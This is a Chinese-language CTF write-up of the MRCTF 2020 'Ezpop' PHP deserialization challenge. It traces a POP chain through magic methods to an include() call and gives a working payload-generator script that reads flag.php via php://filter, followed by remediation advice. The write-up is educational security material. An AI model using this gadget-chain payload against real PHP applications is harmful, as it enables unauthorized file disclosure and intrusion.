# [MRCTF 2020] Ezpop

## 一、题目概述

页面直接给出 `index.php` 源码，入口为 GET 参数 `pop`，存在 `@unserialize($_GET['pop'])`，是一道 PHP 反序列化题。源码定义了 `Modifier`、`Show`、`Test` 三个类，类之间通过魔术方法相互调用，最终能落到 `Modifier::append()` 里的 `include()`。需要构造一条 POP 链，把 `include` 的参数指向 `flag.php`，用伪协议 base64 读出源码中的 flag。

## 二、漏洞原理

### 1. PHP 反序列化与 POP 链

`unserialize()` 会把序列化字符串还原成对象，并按对象类型自动触发相关魔术方法。**POP 链（Property-Oriented Programming）** 不直接调用某个危险函数，而是通过控制对象属性，把分散在不同类里的普通方法和魔术方法串成一条调用链，最终落到敏感操作（ `include`）。

本题涉及的魔术方法触发：

| 魔术方法 | 触发 |
|---|---|
| `__wakeup()` | `unserialize()` 反序列化时触发 |
| `__toString()` | 对象被当作字符串使用时触发 |
| `__get($key)` | 读取不可访问（不存在/私有/受保护）属性时触发 |
| `__invoke()` | 把对象当作函数调用时触发 |

### 2. 源码与逐类分析
#### 1.理清链路
```php
<?php
//flag is in flag.php
//WTF IS THIS?
//Learn From https://ctf.ieki.xyz/library/php.html#%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E9%AD%94%E6%9C%AF%E6%96%B9%E6%B3%95
//And Crack It!
class Modifier {
    protected  $var;
    public function append($value){
        include($value);
    }
    public function __invoke(){
        $this->append($this->var);
    }
}

class Show{
    public $source;
    public $str;
    public function __construct($file='index.php'){
        $this->source = $file;
        echo 'Welcome to '.$this->source."<br>";
    }
    public function __toString(){
        return $this->str->source;
    }

    public function __wakeup(){
        if(preg_match("/gopher|http|file|ftp|https|dict|\.\./i", $this->source)) {
            echo "hacker";
            $this->source = "index.php";
        }
    }
}

class Test{
    public $p;
    public function __construct(){
        $this->p = array();
    }

    public function __get($key){
        $function = $this->p;
        return $function();
    }
}

if(isset($_GET['pop'])){
    @unserialize($_GET['pop']);
}
else{
    $a=new Show;
    highlight_file(__FILE__);
}
```

一层一层分析：
注意序列化不针对函数
1. 找到可以查看flag的地方。
```php
public function append($value){
        include($value);
    }
```
2. 这个append需要Modifier中的__invoke才可以调用。

3. 要触发__invoke,需要Test对象中的：
```php
public function __get($key){
        $function = $this->p;
        return $function();
    }
```

4. 要触发__get,需要访问不可达属性才可以，需要：
```php
public function __toString(){
        return $this->str->source;
    }
```

5. 要触发__toString,需要：
```php
public function __wakeup(){
        if(preg_match("/gopher|http|file|ftp|https|dict|\.\./i", $this->source)) {
            echo "hacker";
            $this->source = "index.php";
        }
    }
```

6. 触发__wakeup,需要：
```php
if(isset($_GET['pop'])){
    @unserialize($_GET['pop']);
}
```
看到了unserialize，想到魔术方法__wakeup。

#### 2.构造payload
理清思路后就可以写出：
```php
<?php
class Modifier {
	protected  $var="php://filter/read=convert.base64-encode/resource=flag.php";
 
} 
class Test{
    public $p;
	
} 
class Show{
    public $source;
    public $str;
    
} 
$pop = new Show();
$pop->source = new Show();
$pop->source->str = new Test();
$pop->source->str->p = new Modifier();
echo urlencode(serialize($pop));
?>
```
**注意要点**：
- 想清楚链头在哪里
- 要注意所有的魔术方法所说的触发，一定是所在类(对象)触发的。

#### 3.得到flag
```
PD9waHAKY2xhc3MgRmxhZ3sKICAgIHByaXZhdGUgJGZsYWc9ICJDVEYyezFiNWJiZDgyLTU5ZGUtNDYyYS05MTE2LWI1ZDIxMDMyNTM2Yn0iOwp9CmVjaG8gIkhlbHAgTWUgRmluZCBGTEFHISI7Cj8+
```
```
CTF2{1b5bbd82-59de-462a-9116-b5d21032536b}
```

## 三、防御与总结

### 漏洞成因

- 直接把用户可控的输入传入 `unserialize()`，反序列化内容完全由攻击者控制；
- 类中存在可串联的魔术方法链，最终落到 `include()` 这类敏感操作；
- 没有对反序列化的数据做类白名单或属性校验。

### 修复建议

1. **避免反序列化用户可控数据**：优先用 JSON 等纯数据格式交换，不要用 `unserialize()` 处理外部输入；
2. **类白名单**：如必须反序列化，限制可还原的类，避免危险类被实例化；
3. **剥离危险方法**：业务代码中不要在魔术方法里写 `include`、`eval`、文件操作等敏感逻辑；
4. **最小权限**：Web 进程限制可包含/读取的目录范围。

### 关键点和易错点

#### 常见魔术方法总结
| 魔术方法 | 触发 |
|---|---|
__destruct|(类执行完毕以后调用，其最主要的作用是拿来做垃圾回收机制。)|
__construct|(类一执行就开始调用，其作用是拿来初始化一些值。)|
__toString|(在对象当做字符串的时候会被调用。)
__wakeup|(该魔术方法在反序列化的时候自动调用，为反序列化生成的对象做一些初始化操作)
__sleep|(在对象被序列化的过程中自动调用。sleep要加数组)
__invoke|(当尝试以调用函数的方式调用一个对象时，方法会被自动调用)
__get|(当访问类中的私有属性或者是不存在的属性以及访问受限，触发__get魔术方法)
__set|(在对象访问私有成员的时候自动被调用，达到了给你看，但是不能给你修改的效果！在对象访问一个私有的成员的时候就会自动的调用该魔术方法)
__call|(当所调用的成员方法不存在（或者没有权限）该类时调用，用于对错误后做一些操作或者提示信息)
__isset|(方法用于检测私有属性值是否被设定。当外部使用isset读类内部进行检测对象是否有具有某个私有成员的时候就会被自动调用！)
__unset|(方法用于删除私有属性。在外部调用类内部的私有成员的时候就会自动的调用__unset魔术方法)


#### 为什么用 `php://filter` 而不是直接 `include('flag.php')`

直接 `include('flag.php')` 会把 flag.php 当作 PHP 执行，页面上看不到源码。用 `php://filter/read=convert.base64-encode/resource=flag.php` 先把文件内容 base64 编码后输出，再解码即可拿到源码和 flag。

#### 传入 payload 并解码

把脚本输出的序列化串 URL 编码后作为 `pop` 参数传入：

```text
/?pop=<urlencode(serialize($b))>
```

页面回显 `flag.php` 源码的 base64 字符串，解码后即可看到 `$flag`。

#### protected 属性的序列化细节

`Modifier::$var` 是 `protected` 属性，序列化后属性名形如 `\0*\0var`，中间含空字节 `\0`。用 `urlencode()` 编码可避免空字节在传输中被截断，直接把编码后的串放进 URL 即可。


